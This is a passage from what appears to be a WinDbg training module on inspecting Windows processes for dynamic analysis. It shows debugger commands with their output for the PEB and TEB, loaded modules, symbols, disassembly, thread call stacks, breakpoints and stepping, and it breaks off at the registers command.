        [+0x004] Initialized      : 0x1 [Type: unsigned char]
        [+0x008] SsHandle         : 0x0 [Type: void *]
        [+0x010] InLoadOrderModuleList [Type: _LIST_ENTRY]
        [+0x020] InMemoryOrderModuleList [Type: _LIST_ENTRY]
        [+0x030] InInitializationOrderModuleList [Type: _LIST_ENTRY]
    <SNIP>
```

The [Thread Environment Block (TEB)](https://en.wikipedia.org/wiki/Win32_Thread_Information_Block) is a runtime data structure that stores information specific to each thread within a running process, such as the thread ID, thread's stack limits, [thread-local storage (TLS)](https://en.wikipedia.org/wiki/Thread-local_storage) data, and exception handling data. In WinDbg, the TEB address of a thread can be found using the [@$teb](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pseudo-register-syntax#automatic-pseudo-registers) built-in variable. Each thread has its own TEB, unlike the PEB, which pertains to the entire process.

The `TEB` structure is the representation of the TEB. We can display the layout and contents of the TEB structure of the current thread using the `dt` command as follows:

```shell
0:000> dt nt!_TEB @$teb
  
ntdll!_TEB
   +0x000 NtTib            : _NT_TIB
   +0x038 EnvironmentPointer : (null) 
   +0x040 ClientId         : _CLIENT_ID
   +0x050 ActiveRpcHandle  : (null) 
   +0x058 ThreadLocalStoragePointer : (null) 
   +0x060 ProcessEnvironmentBlock : 0x000000ec`67c51000 _PEB
   +0x068 LastErrorValue   : 0
   +0x06c CountOfOwnedCriticalSections : 0
   +0x070 CsrClientThread  : (null) 
   +0x078 Win32ThreadInfo  : (null) 
   <SNIP>
```

In the same way, we can use the `dx` command, which also recognizes the pointer to the TEB:

```shell
0:027> dx @$teb
@$teb                 : 0xa7c0d82000 [Type: _TEB *]
  
    [+0x000] NtTib            [Type: _NT_TIB]
    [+0x038] EnvironmentPointer : 0x0 [Type: void *]
    [+0x040] ClientId         [Type: _CLIENT_ID]
    [+0x050] ActiveRpcHandle  : 0x0 [Type: void *]
    [+0x058] ThreadLocalStoragePointer : 0x0 [Type: void *]
    [+0x060] ProcessEnvironmentBlock : 0xa7c0d45000 [Type: _PEB *]
    [+0x068] LastErrorValue   : 0x0 [Type: unsigned long]
    [+0x06c] CountOfOwnedCriticalSections : 0x0 [Type: unsigned long]
    [+0x070] CsrClientThread  : 0x0 [Type: void *]
    [+0x078] Win32ThreadInfo  : 0x0 [Type: void *]
    <SNIP>
```

---

## Modules

Loaded modules are an important aspect when it comes to dynamic analysis. Modules loaded by a process can provide insights into what interfaces the process requires and thus give further clues about its purpose. For instance, a process that loads the `ws2_32.dll` module indicates that it may require network communication interfaces and the ability to interact with sockets. Loading `rpcrt4.dll` can demonstrate that the process needs to perform RPC calls.
  
The [lm](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/lm--list-loaded-modules-) (List Modules) allows us to list the modules that are loaded at a given point during the execution flow of the debugged process. The `lm f` command will also display module paths.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that a "module" does not necessarily refer to a DLL, but to any object in PE format that can be loaded into memory. Nothing prevents a process from loading an .exe file and using the interfaces it exposes.</p>
    </div>
</div>

```shell
0:027> lmf
<SNIP>

00007fff`92e60000 00007fff`93005000   OLE32    C:\Windows\System32\OLE32.dll
00007fff`93090000 00007fff`93142000   ADVAPI32 C:\Windows\System32\ADVAPI32.dll
00007fff`93150000 00007fff`93181000   IMM32    C:\Windows\System32\IMM32.DLL
00007fff`936a0000 00007fff`93750000   clbcatq  C:\Windows\System32\clbcatq.dll
00007fff`93910000 00007fff`93a24000   RPCRT4   C:\Windows\System32\RPCRT4.dll
00007fff`93a30000 00007fff`93bde000   USER32   C:\Windows\System32\USER32.dll
00007fff`93be0000 00007fff`93c3e000   SHLWAPI  C:\Windows\System32\SHLWAPI.dll
00007fff`93c40000 00007fff`93c48000   psapi    C:\Windows\System32\psapi.dll
00007fff`93c50000 00007fff`93cf7000   msvcrt   C:\Windows\System32\msvcrt.dll
00007fff`93d50000 00007fff`93f67000   ntdll    C:\Windows\SYSTEM32\ntdll.dll
<SNIP>
```

We can select a particular module by adding the `m` parameter followed by the module's name:

```shell
0:027> lm fm ntdll
Browse full module list
  
start             end                 module name
00007fff`93d50000 00007fff`93f67000   ntdll    C:\Windows\SYSTEM32\ntdll.dll 
```

We can naturally calculate the size of the DLL by performing a subtraction. We can deduce that `ntdll.dll` occupies approximately 2 MB in memory:

```shell
0:027> dx 0x00007ffe`4f4c8000-0x00007ffe`4f2d0000,d
  
0x00007ffe`4f4c8000-0x00007ffe`4f2d0000,d : 2064384
```

The [!dlls](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-dlls) command provides a list of all DLLs that are currently loaded into the process's address space, along with information such as their base addresses, entry points, and sizes. It also shows the module's name and path, which helps in identifying the exact location of the DLL on the file system:
  
```shell
0:000> !dlls
This is Win8 with the loader DAG.

0x249c9962d10: C:\Users\admin\source\repos\Program\x64\Release\Program.exe
      Base   0x7ff6d5220000  EntryPoint  0x7ff6d5221380  Size        0x00008000    DdagNode     0x249c9962e60
      Flags  0x000022cc  TlsIndex    0x00000000  LoadCount   0xffffffff    NodeRefCount 0x00000000
             <unknown>
             LDRP_LOAD_NOTIFICATIONS_SENT
             LDRP_IMAGE_DLL

0x249c9962b40: C:\WINDOWS\SYSTEM32\ntdll.dll
      Base   0x7ffe4f2d0000  EntryPoint  0x00000000  Size        0x001f8000    DdagNode     0x249c9962c90
      Flags  0x0000a2c4  TlsIndex    0x00000000  LoadCount   0xffffffff    NodeRefCount 0x00000000
             <unknown>
             LDRP_IMAGE_DLL

0x249c9963260: C:\WINDOWS\System32\KERNEL32.DLL
```

The [!dh](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-dh) command is used to display the headers details of a specific in-memory loaded PE module:

```shell
1:018> !dh -h
Usage: dh [options] address

Dumps headers from an image based at address

Options:

   -a      Dump everything
   -f      Dump file headers
   -s      Dump section headers
   -e      Dump exports
   -i      Dump imports
```

The `-i` or `-imp` parameter will allow us to display the import table of the module, thus showing all the functions it imports. In the following example, we want to display the functions that were `imported` by the currently debugged process, i.e., `powershell.exe` in this case:

```shell
0:024> !dh -i powershell
			   
       <SNIP>
       00007FFE4E57E310  488 UnmapViewOfFile
       00007FFE4E57FC90  281 GetVersionExW
       00007FFE4E580130  1DA GetLocaleInfoW
       00007FFE4E580E40  27C GetUserDefaultUILanguage
       00007FFE4E580970  245 GetSystemDefaultUILanguage
       00007FFE4E5824E0  3DE SearchPathW
       00007FFE4E57B690  128 FindResourceExW
       00007FFE4E575950  26E GetTickCount
       <SNIP>		
```

To display the functions that are exported by the `kernel32.dll` module and their addresses we can use the `-e` option:

			   
```shell
0:024> !dh -e kernel32
   ordinal hint target           name
			   
      <SNIP>
      1138 1137 00007FFE4E585670 ReadConsoleInputW
      1139 1138 00007FFE4E5857C0 ReadConsoleOutputA
      1140 1139 00007FFE4E5857D0 ReadConsoleOutputAttribute
      1141 1140 00007FFE4E5857E0 ReadConsoleOutputCharacterA
      1142 1141 00007FFE4E5857F0 ReadConsoleOutputCharacterW
      1143 1142 00007FFE4E585800 ReadConsoleOutputW
      1144 1143 00007FFE4E585680 ReadConsoleW
      <SNIP>		   
```

The `!dh -s` command is used to display the section headers of a specific module. In the example below, we dump the sections of the currently debugged PowerShell program. Notably, we obtain the size (virtual size) and relative address (virtual address) of each section:

```shell
0:024> !dh -s powershell

SECTION HEADER #1
   .text name
    94B5 virtual size
    1000 virtual address
    9600 size of raw data
     400 file pointer to raw data
       0 file pointer to relocation table
       0 file pointer to line numbers
       0 number of relocations
       0 number of line numbers
60000020 flags
         Code
         (no align specified)
         Execute Read

SECTION HEADER #2
  .rdata name
    BCF2 virtual size
    B000 virtual address
    BE00 size of raw data
    9A00 file pointer to raw data
       0 file pointer to relocation table
       0 file pointer to line numbers
       0 number of relocations
       0 number of line numbers
40000040 flags
         Initialized Data
         (no align specified)
         Read Only
<SNIP>
```

---

## Functions & Symbols

The [x](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/x--examine-symbols-) command is used to examine and list function symbols. In the following example, we'll search for all functions belonging to the `ntdll.dll` module whose names contain the wildcard "`NtAllocate`":

```shell
0:000> x ntdll!*NtAllocate*
			   
00007ffe`4f2d6258 ntdll!RtlpHpSegSegmentAllocate (void)
00007ffe`4f36d850 ntdll!NtAllocateVirtualMemory (NtAllocateVirtualMemory)
00007ffe`4f2d5380 ntdll!RtlSparseArrayElementAllocated (RtlSparseArrayElementAllocated)
00007ffe`4f36e360 ntdll!NtAllocateLocallyUniqueId (NtAllocateLocallyUniqueId)
00007ffe`4f36e3a0 ntdll!NtAllocateUserPhysicalPages (NtAllocateUserPhysicalPages)
00007ffe`4f36e3c0 ntdll!NtAllocateUserPhysicalPagesEx (NtAllocateUserPhysicalPagesEx)
00007ffe`4f36e3e0 ntdll!NtAllocateUuids (NtAllocateUuids)
00007ffe`4f36e380 ntdll!NtAllocateReserveObject (NtAllocateReserveObject)
00007ffe`4f36e400 ntdll!NtAllocateVirtualMemoryEx (NtAllocateVirtualMemoryEx)			   
```

In the example below, we are looking for all functions in the `kernelbase.dll` module that begin with "`VirtualAlloc`":
			   
```shell
0:000> x Kernelbase!VirtualAlloc*
00007ffe`4d00de70 KERNELBASE!VirtualAllocExNuma (void)
00007ffe`4cfee580 KERNELBASE!VirtualAlloc (void)
00007ffe`4d0b3a80 KERNELBASE!VirtualAlloc2FromApp (VirtualAlloc2FromApp)
00007ffe`4d00de40 KERNELBASE!VirtualAllocEx (VirtualAllocEx)
00007ffe`4d0b3ac0 KERNELBASE!VirtualAllocFromApp (VirtualAllocFromApp)
00007ffe`4d0b39d0 KERNELBASE!VirtualAlloc2 (VirtualAlloc2)
```

To search for structure names, we'll use `dt` instead of `x`. `dt` also accepts wildcards:

```shell
0:024> dt ntdll!_IMAGE*
          ntdll!_IMAGE_NT_HEADERS64
          ntdll!_IMAGE_DOS_HEADER
          ntdll!_IMAGE_FILE_HEADER
          ntdll!_IMAGE_OPTIONAL_HEADER64
          ntdll!_IMAGE_RUNTIME_FUNCTION_ENTRY
          ntdll!_IMAGE_DATA_DIRECTORY
```

In WinDbg, the [.printf](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-printf) command is used to format and display text output, similar to the printf function in C. It allows us to include formatted strings, values, and expressions in our output:

```shell
0:000> .printf "Hello World !\n" 
Hello World !
```

In the example above, `%y` is a format specifier used to display a symbol associated with a specific address. It is particularly useful for displaying addresses in a human-readable format, showing both the symbol and its location:

```shell
0:000> .printf "%y\n", 00007ffe`4cfee5c8 
			   
KERNELBASE!VirtualAlloc+0x48 (00007ffe`4cfee
```

WinDbg also allows us to disassemble a routine using [u](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/u--unassemble-), and see the sequence of instructions that are performed once this specific routine is being invoked:

```shell
0:024> u KERNELBASE!PrefetchVirtualMemory
KERNELBASE!PrefetchVirtualMemory:
00007ffe`4d017780 44894c2420      mov     dword ptr [rsp+20h],r9d
00007ffe`4d017785 4883ec38        sub     rsp,38h
00007ffe`4d017789 4d8bc8          mov     r9,r8
00007ffe`4d01778c c744242804000000 mov     dword ptr [rsp+28h],4
00007ffe`4d017794 4c8bc2          mov     r8,rdx
00007ffe`4d017797 488d442458      lea     rax,[rsp+58h]
00007ffe`4d01779c 33d2            xor     edx,edx
00007ffe`4d01779e 4889442420      mov     qword ptr [rsp+20h],rax
```

We can also specify the number of instructions to be displayed with `L`. To display the first 13 instructions, we can execute the following command:
			   
```shell
0:028> u kernelbase!VirtualAlloc l0n13

KERNELBASE!VirtualAlloc:
00007ffa`a98ca9a0 4883ec38        sub     rsp,38h
00007ffa`a98ca9a4 4889542448      mov     qword ptr [rsp+48h],rdx
00007ffa`a98ca9a9 48894c2440      mov     qword ptr [rsp+40h],rcx
00007ffa`a98ca9ae 4885c9          test    rcx,rcx
00007ffa`a98ca9b1 740f            je      KERNELBASE!VirtualAlloc+0x22 (00007ffa`a98ca9c2)
00007ffa`a98ca9b3 8b059f463200    mov     eax,dword ptr [KERNELBASE!SysInfo+0x18 (00007ffa`a9bef058)]
00007ffa`a98ca9b9 483bc8          cmp     rcx,rax
00007ffa`a98ca9bc 0f8280e30b00    jb      KERNELBASE!VirtualAlloc+0xbe3a2 (00007ffa`a9988d42)
00007ffa`a98ca9c2 4183e0c0        and     r8d,0FFFFFFC0h
00007ffa`a98ca9c6 44894c2428      mov     dword ptr [rsp+28h],r9d
00007ffa`a98ca9cb 4489442420      mov     dword ptr [rsp+20h],r8d
00007ffa`a98ca9d0 4c8d4c2448      lea     r9,[rsp+48h]
00007ffa`a98ca9d5 4533c0          xor     r8d,r8d
```
			   
The [uf](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/uf--unassemble-function-) command will also display all the internal branches of the function:

```shell
0:024> uf KERNELBASE!PrefetchVirtualMemory
			   
KERNELBASE!PrefetchVirtualMemory:
00007ffe`4d017780 44894c2420      mov     dword ptr [rsp+20h],r9d
00007ffe`4d017785 4883ec38        sub     rsp,38h
00007ffe`4d017789 4d8bc8          mov     r9,r8
00007ffe`4d01778c c744242804000000 mov     dword ptr [rsp+28h],4
00007ffe`4d017794 4c8bc2          mov     r8,rdx
00007ffe`4d017797 488d442458      lea     rax,[rsp+58h]
00007ffe`4d01779c 33d2            xor     edx,edx
00007ffe`4d01779e 4889442420      mov     qword ptr [rsp+20h],rax
00007ffe`4d0177a3 48ff1556e01500  call    qword ptr [KERNELBASE!_imp_NtSetInformationVirtualMemory (00007ffe`4d175800)]
00007ffe`4d0177aa 0f1f440000      nop     dword ptr [rax+rax]
00007ffe`4d0177af 85c0            test    eax,eax
00007ffe`4d0177b1 0f88ed2e0500    js      KERNELBASE!PrefetchVirtualMemory+0x52f24 (00007ffe`4d06a6a4)  Branch

KERNELBASE!PrefetchVirtualMemory+0x37:
00007ffe`4d0177b7 b801000000      mov     eax,1

KERNELBASE!PrefetchVirtualMemory+0x3c:
00007ffe`4d0177bc 4883c438        add     rsp,38h
00007ffe`4d0177c0 c3              ret

KERNELBASE!PrefetchVirtualMemory+0x52f24:
00007ffe`4d06a6a4 8bc8            mov     ecx,eax
00007ffe`4d06a6a6 e8c5a0f5ff      call    KERNELBASE!BaseSetLastNTError (00007ffe`4cfc4770)
00007ffe`4d06a6ab 33c0            xor     eax,eax
00007ffe`4d06a6ad e90ad1faff      jmp     KERNELBASE!PrefetchVirtualMemory+0x3c (00007ffe`4d0177bc)  Branch
```


# Threads, Memory, Registers Commands


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **ToDebug.exe Sample**: `C:\Tools\windbg-module\ToDebug.exe`

**Note**: WinDbg shortcut is placed on the desktop in the target (VM).


---

## Threads & Call Stacks

### ~ (Thread Status)

The [~](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/---thread-status-) command manages and interacts with threads within the debugged process. Without arguments, the command `~` summarizes each thread, including its state, TEB, thread ID, and current context.

```shell
0:000> ~

0  Id: 598c.96e0 Suspend: 1 Teb: 000000ec`67c52000 Unfrozen
   1  Id: 598c.5bdc Suspend: 1 Teb: 000000ec`67c54000 Unfrozen
   2  Id: 598c.5094 Suspend: 1 Teb: 000000ec`67c56000 Unfrozen
   3  Id: 598c.3f28 Suspend: 1 Teb: 000000ec`67c58000 Unfrozen
```

We can switch the debugging context to a specific thread using `~[id]s`, knowing the `id` is the ID in the list above, not the Thread ID. It allows us to view and manipulate information specific to that thread. For instance, `~1s` selects the thread with `ID 1.`:

```shell
0:000> ~1s
ntdll!NtWaitForWorkViaWorkerFactory+0x14:
00007ffe`4f370ff4 c3              ret
```

As previously mentioned, each thread has its own TEB. We can verify this by switching between threads and checking the TEB pointer value:

```shell
0:001> ~2s
ntdll!NtWaitForWorkViaWorkerFactory+0x14:
00007ffe`4f370ff4 c3              ret

0:002> ? @$teb
Evaluate expression: 1015353270272 = 000000ec`67c56000

0:002> ~3s
ntdll!NtWaitForWorkViaWorkerFactory+0x14:
00007ffe`4f370ff4 c3              ret

0:003> ? @$teb
Evaluate expression: 1015353278464 = 000000ec`67c58000
```

The thread call stack is a crucial structure when it comes to dynamic process analysis, as it provides a view of a program's execution steps. When a process runs, each function call is pushed onto the stack along with its arguments and return address, allowing us to trace the program's control flow. By examining the stack, we can follow the process behavior, identify suspicious call successions, detect evasion techniques such as unconventional or abnormal function calls, and understand the interactions of the process with the environment in which it executes.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that each operating system has its own calling convention and, thus, its own structuring of the call stack. We can refer to  <a href="https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170">Microsoft’s documentation</a> to learn more about the calling convention on x64 Windows.</p>
    </div>
</div>

### k (Stack Backtrace)

The [k](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/k--kb--kc--kd--kp--kp--kv--display-stack-backtrace-) command displays the focused thread's call stack, showing the sequence of function calls that led to the current execution point. Let's suppose the current execution point is the `NtAllocateVirtualMemory` system call. We see that `NtAllocateVirtualMemory` was called from `VirtualAlloc`, which in turn was invoked from the program's main function:


```shell
0:000> k

# Child-SP          RetAddr               Call Site
00 000000f0`5fbdfd48 00007ffe`4cfee5c8     ntdll!NtAllocateVirtualMemory
01 000000f0`5fbdfd50 00007ff6`d522108f     KERNELBASE!VirtualAlloc+0x48
02 000000f0`5fbdfd90 00007ff6`d5221310     Program!main+0x1f
03 (Inline Function) --------`--------     Program!invoke_main+0x22
04 000000f0`5fbdfdc0 00007ffe`4e577344     Program!__scrt_common_main_seh+0x10c
05 000000f0`5fbdfe00 00007ffe`4f31cc91     KERNEL32!BaseThreadInitThunk+0x14
06 000000f0`5fbdfe30 00000000`00000000     ntdll!RtlUserThreadStart+0x21
```

We can also choose to display a specific number of stack frames. To display only the last two frames, we can use the following command:


```shell
0:000> k 2

# Child-SP          RetAddr               Call Site
00 000000f0`5fbdfd48 00007ffe`4cfee5c8     ntdll!NtAllocateVirtualMemory
01 000000f0`5fbdfd50 00007ff6`d522108f     KERNELBASE!VirtualAlloc+0x48
```

### @$ra (Return Address)

The built-in variable [@$ra](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pseudo-register-syntax#automatic-pseudo-registers) indicates the current return address to which the running function will return once it has completed:


```shell
0:000> ? @$ra

Evaluate expression: 140730190194120 = 00007ffe`4cfee5c8
```

This address can also be obtained by resolving the value pointed to by the stack pointer, i.e., `RSP`. We can use the `poi()` operator to determine the value pointed to by an address. `poi()` works with `?` as with `dt`. The `@` sign can be used to obtain the value of a register. In the following example, `RSP` is obtained with `@rsp`:

```shell
0:000> ? poi(@rsp)

Evaluate expression: 140730190194120 = 00007ffe`4cfee5c8
```

We can also use `dx` to find the value pointed to by a pointer, as we would in C/C++:

```shell
0:027> dx (void**)@rsp

(void**)@rsp                 : 0xf05fbdfd48 [Type: void * *]
    0x7ffe4cfee5c8 [Type: void *]
```

The `~*k` command displays the call stacks of all threads within the debugged process. In detail, `~*` indicates that the command should apply to threads, and `k` displays the call stack of the specified thread(s).

```shell
0:000> ~*k

.  0  Id: 6420.9ec8 Suspend: 4096 Teb: 00000001`31658000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 00000001`3154fbd0 00007ff7`22a8160c     htb_ex_clang_obf!main+0x113
01 (Inline Function) --------`--------     htb_ex_clang_obf!invoke_main+0x22 
02 00000001`3154fd50 00007ffe`4e577344     htb_ex_clang_obf!__scrt_common_main_seh+0x10c 
03 00000001`3154fd90 00007ffe`4f31cc91     KERNEL32!BaseThreadInitThunk+0x14
04 00000001`3154fdc0 00000000`00000000     ntdll!RtlUserThreadStart+0x21

   1  Id: 6420.d68 Suspend: 4096 Teb: 00000001`3165c000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 00000001`319ff7b8 00000000`00000000     ntdll!NtProtectVirtualMemory+0x14

   2  Id: 6420.8118 Suspend: 4096 Teb: 00000001`31660000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 00000001`31bff728 00000000`0000007f     ntdll!NtProtectVirtualMemory+0x14
01 00000001`31bff730 00000000`00000000     0x7f

   3  Id: 6420.91d4 Suspend: 4096 Teb: 00000001`3165e000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 00000001`31aff468 00007ffe`4f324554     ntdll!NtProtectVirtualMemory+0x14
01 00000001`31aff470 00007ffe`4f3028a4     ntdll!LdrpDoPostSnapWork+0x78
02 00000001`31aff4c0 00007ffe`4f3302d1     ntdll!LdrpSnapModule+0x4b4
03 00000001`31aff5c0 00007ffe`00000000     ntdll!LdrpProcessWork+0x1d5
04 00000001`31aff620 000001e5`5b6a2d20     0x00007ffe`00000000
<SNIP>
```

---

## Breakpoints & Execution Flow Control

Breakpoints are stop points we define, at which the program hands control back to the debugger once its execution flow reaches them. For example, we would use breakpoints to analyze the process's state, such as its call stack or register state, when it reaches the address of a critical function, such as one that allocates or frees memory.

### bp (Set Breakpoint)

The [bp](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/bp--bu--bm--set-breakpoint-) command will allow you to set a breakpoint on a specific function. Once the execution flow reaches a function on which we have set a breakpoint, the program stops and hands over to the debugger. The `g` command resumes the program's execution until the next breakpoint is reached. If no breakpoints are defined, the program will continue its execution until it terminates by any means.

The following command sets a breakpoint on `kernelbase!VirtualAlloc` with `bp` and summarizes program execution with `g`. Once execution has reached this function, the program stops and hands over to the debugger:

```shell
0:000> bp kernelbase!VirtualAlloc

0:000> g
Breakpoint 0 hit
KERNELBASE!VirtualAlloc:
00007ffe`4cfee580 4883ec38        sub     rsp,38
```

We could also use the `bp` command to set a breakpoint on a raw memory address, as shown below:

```shell
0:000> bp 00007ffe`4cfee580
```

### bl (List Breakpoint)

The [bl](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/bl--breakpoint-list-) command lists all the breakpoints that we have set:

```shell
0:022> bp Kernelbase!VirtualProtect
0:022> bp Kernelbase!VirtualProtectEx
0:022> bp Kernelbase!VirtualFree

0:022> bl
     0 e Disable Clear  00007ffe`4cfee580     0001 (0001)  0:**** KERNELBASE!VirtualAlloc
     1 e Disable Clear  00007ffe`4cffd960     0001 (0001)  0:**** KERNELBASE!VirtualProtect
     2 e Disable Clear  00007ffe`4d00d580     0001 (0001)  0:**** KERNELBASE!VirtualProtectEx
     3 e Disable Clear  00007ffe`4cff2620     0001 (0001)  0:**** KERNELBASE!VirtualFree
```

The [bc](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/bc--breakpoint-clear-) command deletes a breakpoint defined by its id.

```shell
0:000> bl
   
   0 e Disable Clear  00007ffe`4cfee580     0001 (0001)  0:**** KERNELBASE!VirtualAlloc
     1 e Disable Clear  00007ffe`4f36d850     0001 (0001)  0:**** ntdll!NtAllocateVirtualMemory

0:000> bc 1

0:000> bl
     0 e Disable Clear  00007ffe`4cfee580     0001 (0001)  0:**** KERNELBASE!VirtualAlloc
```

We can also remove all defined breakpoints with `bc *`.

As shown before, the `g` command will resume the execution of the program from its current point of execution until it either hits a breakpoint, encounters a critical error, or reaches the end of the program (`NtTerminateProcess`):

```shell
0:000> g
Breakpoint 0 hit
KERNELBASE!VirtualAlloc:
00007ffe`4cfee580 4883ec38        sub     rsp,38h

0:000> g

<SNIP>

ntdll!NtTerminateProcess+0x14:
00007ffe`4f36dae4 c3              ret
```

### gu (Go Until Return)

The [gu](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/gu--go-up-) (Go until return) command summarizes execution until the return address of the current function is reached:

```shell
0:022> k

 # Child-SP          RetAddr               Call Site
00 0000006a`9028a8a8 00007ffe`3575c0aa     KERNELBASE!VirtualAlloc
01 0000006a`9028a8b0 00007ffe`35676054     clr!CExecutionEngine::ClrVirtualAlloc+0x4a
02 0000006a`9028a920 00007ffe`3566b066     clr!UnlockedLoaderHeap::GetMoreCommittedPages+0x84
03 0000006a`9028a960 00007ffe`3566aaba     clr!LoaderHeap::RealAllocMemUnsafe+0x106
04 0000006a`9028a9e0 00007ffe`35664372     clr!MethodTableBuilder::AllocateNewMT+0x35a
05 0000006a`9028aac0 00007ffe`35663349     clr!MethodTableBuilder::SetupMethodTable2+0x1d2

0:022> gu
clr!CExecutionEngine::ClrVirtualAlloc+0x4a:
00007ffe`3575c0aa 488bd8          mov     rbx,rax

0:022> gu
clr!UnlockedLoaderHeap::GetMoreCommittedPages+0x84:
00007ffe`35676054 4885c0          test    rax,rax

0:022> gu
clr!LoaderHeap::RealAllocMemUnsafe+0x106:
00007ffe`3566b066 85c0            test    eax,eax

0:022> k
 # Child-SP          RetAddr               Call Site
00 0000006a`9028a960 00007ffe`3566aaba     clr!LoaderHeap::RealAllocMemUnsafe+0x106
01 0000006a`9028a9e0 00007ffe`35664372     clr!MethodTableBuilder::AllocateNewMT+0x35a
02 0000006a`9028aac0 00007ffe`35663349     clr!MethodTableBuilder::SetupMethodTable2+0x1d2
```

The [p](http://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/p--step-) and [t](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/t--trace-) commands are used for step-by-step execution during debugging. 

The `p` command allows us to execute the current instruction and then move to the next one without stepping into any function calls within the current instruction. In other words, if the current line contains a function call, `p` will execute the function but won't step inside it; execution continues at the next line within the same function you're in.

The `t` command also executes the current line of code, but if that line contains a function call, `t` will take us inside that function and allow us to step through it line by line.

Let's illustrate the use of these two commands. In this example, the execution flow is stopped at `VirtualAlloc+0x2b`, and the [u](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/u--unassemble-) command allows us to see the instructions that compose it. 
We notice that a `call` is made at some point to `KERNELBASE!_imp_NtAllocateVirtualMemory`.

```shell
0:024> u @rip

KERNELBASE!VirtualAlloc+0x2b:
00007fff`912aa6db 4489442420      mov     dword ptr [rsp+20h],r8d
00007fff`912aa6e0 4c8d4c2448      lea     r9,[rsp+48h]
00007fff`912aa6e5 4533c0          xor     r8d,r8d
00007fff`912aa6e8 488d542440      lea     rdx,[rsp+40h]
00007fff`912aa6ed 498d48ff        lea     rcx,[r8-1]
00007fff`912aa6f1 48ff15906f2100  call    qword ptr [KERNELBASE!_imp_NtAllocateVirtualMemory (00007fff`914c1688)]
00007fff`912aa6f8 0f1f440000      nop     dword ptr [rax+rax]
00007fff`912aa6fd 85c0            test    eax,eax
```

If we keep hitting `p`, the execution flow "jumps" over the `call` as if it was a normal instruction. The `call` was made, but we didn't want to be taken to it:

```shell
<SNIP>

0:024> p
KERNELBASE!VirtualAlloc+0x3d:
00007fff`912aa6ed 498d48ff        lea     rcx,[r8-1]

0:024> p
KERNELBASE!VirtualAlloc+0x41:
00007fff`912aa6f1 48ff15906f2100  call    qword ptr [KERNELBASE!_imp_NtAllocateVirtualMemory (00007fff`914c1688)] ds:00007fff`914c1688={ntdll!NtAllocateVirtualMemory (00007fff`93df0690)}

0:024> p
KERNELBASE!VirtualAlloc+0x48:
00007fff`912aa6f8 0f1f440000      nop     dword ptr [rax+rax]
```

Using the same example, but this time with `t`, we see that the execution flow will take us to the `ntdll!NtAllocateVirtualMemory` system call function:

```shell
<SNIP>

0:024> t
KERNELBASE!VirtualAlloc+0x38:
00007fff`912aa6e8 488d542440      lea     rdx,[rsp+40h]

0:024> t
KERNELBASE!VirtualAlloc+0x3d:
00007fff`912aa6ed 498d48ff        lea     rcx,[r8-1]

0:024> t
KERNELBASE!VirtualAlloc+0x41:
00007fff`912aa6f1 48ff15906f2100  call    qword ptr [KERNELBASE!_imp_NtAllocateVirtualMemory (00007fff`914c1688)] ds:00007fff`914c1688={ntdll!NtAllocateVirtualMemory (00007fff`93df0690)}

0:024> t
ntdll!NtAllocateVirtualMemory:
00007fff`93df0690 4c8bd1          mov     r10,rcx
0:024> u @rip

ntdll!NtAllocateVirtualMemory:
00007fff`93df0690 4c8bd1          mov     r10,rcx
00007fff`93df0693 b818000000      mov     eax,18h
00007fff`93df0698 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007fff`93df06a0 7503            jne     ntdll!NtAllocateVirtualMemory+0x15 (00007fff`93df06a5)
00007fff`93df06a2 0f05            syscall
00007fff`93df06a4 c3              ret
00007fff`93df06a5 cd2e            int     2Eh
00007fff`93df06a7 c3              ret
```

### pt (Step to Next Return)

The [pt](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pt--step-to-next-return-) command allows us to jump directly to the end of the function, i.e., to its `ret` instruction, which marks its return:

```shell
0:024> bp ntdll!NtCreateThreadEx

0:024> g
Breakpoint 0 hit
ntdll!NtCreateThreadEx:
00007fff`93df1c60 4c8bd1          mov     r10,rcx

0:024> u @rip
ntdll!NtCreateThreadEx:
00007fff`93df1c60 4c8bd1          mov     r10,rcx
00007fff`93df1c63 b8c7000000      mov     eax,0C7h
00007fff`93df1c68 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007fff`93df1c70 7503            jne     ntdll!NtCreateThreadEx+0x15 (00007fff`93df1c75)
00007fff`93df1c72 0f05            syscall
00007fff`93df1c74 c3              ret
00007fff`93df1c75 cd2e            int     2Eh
00007fff`93df1c77 c3              ret

0:024> pt
ntdll!NtCreateThreadEx+0x14:
00007fff`93df1c74 c3              ret
```

---

## Registers

### r (Registers Status)

The [r](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/r--registers-) command displays the status of CPU registers and segment registers.

```shell
0:000> r

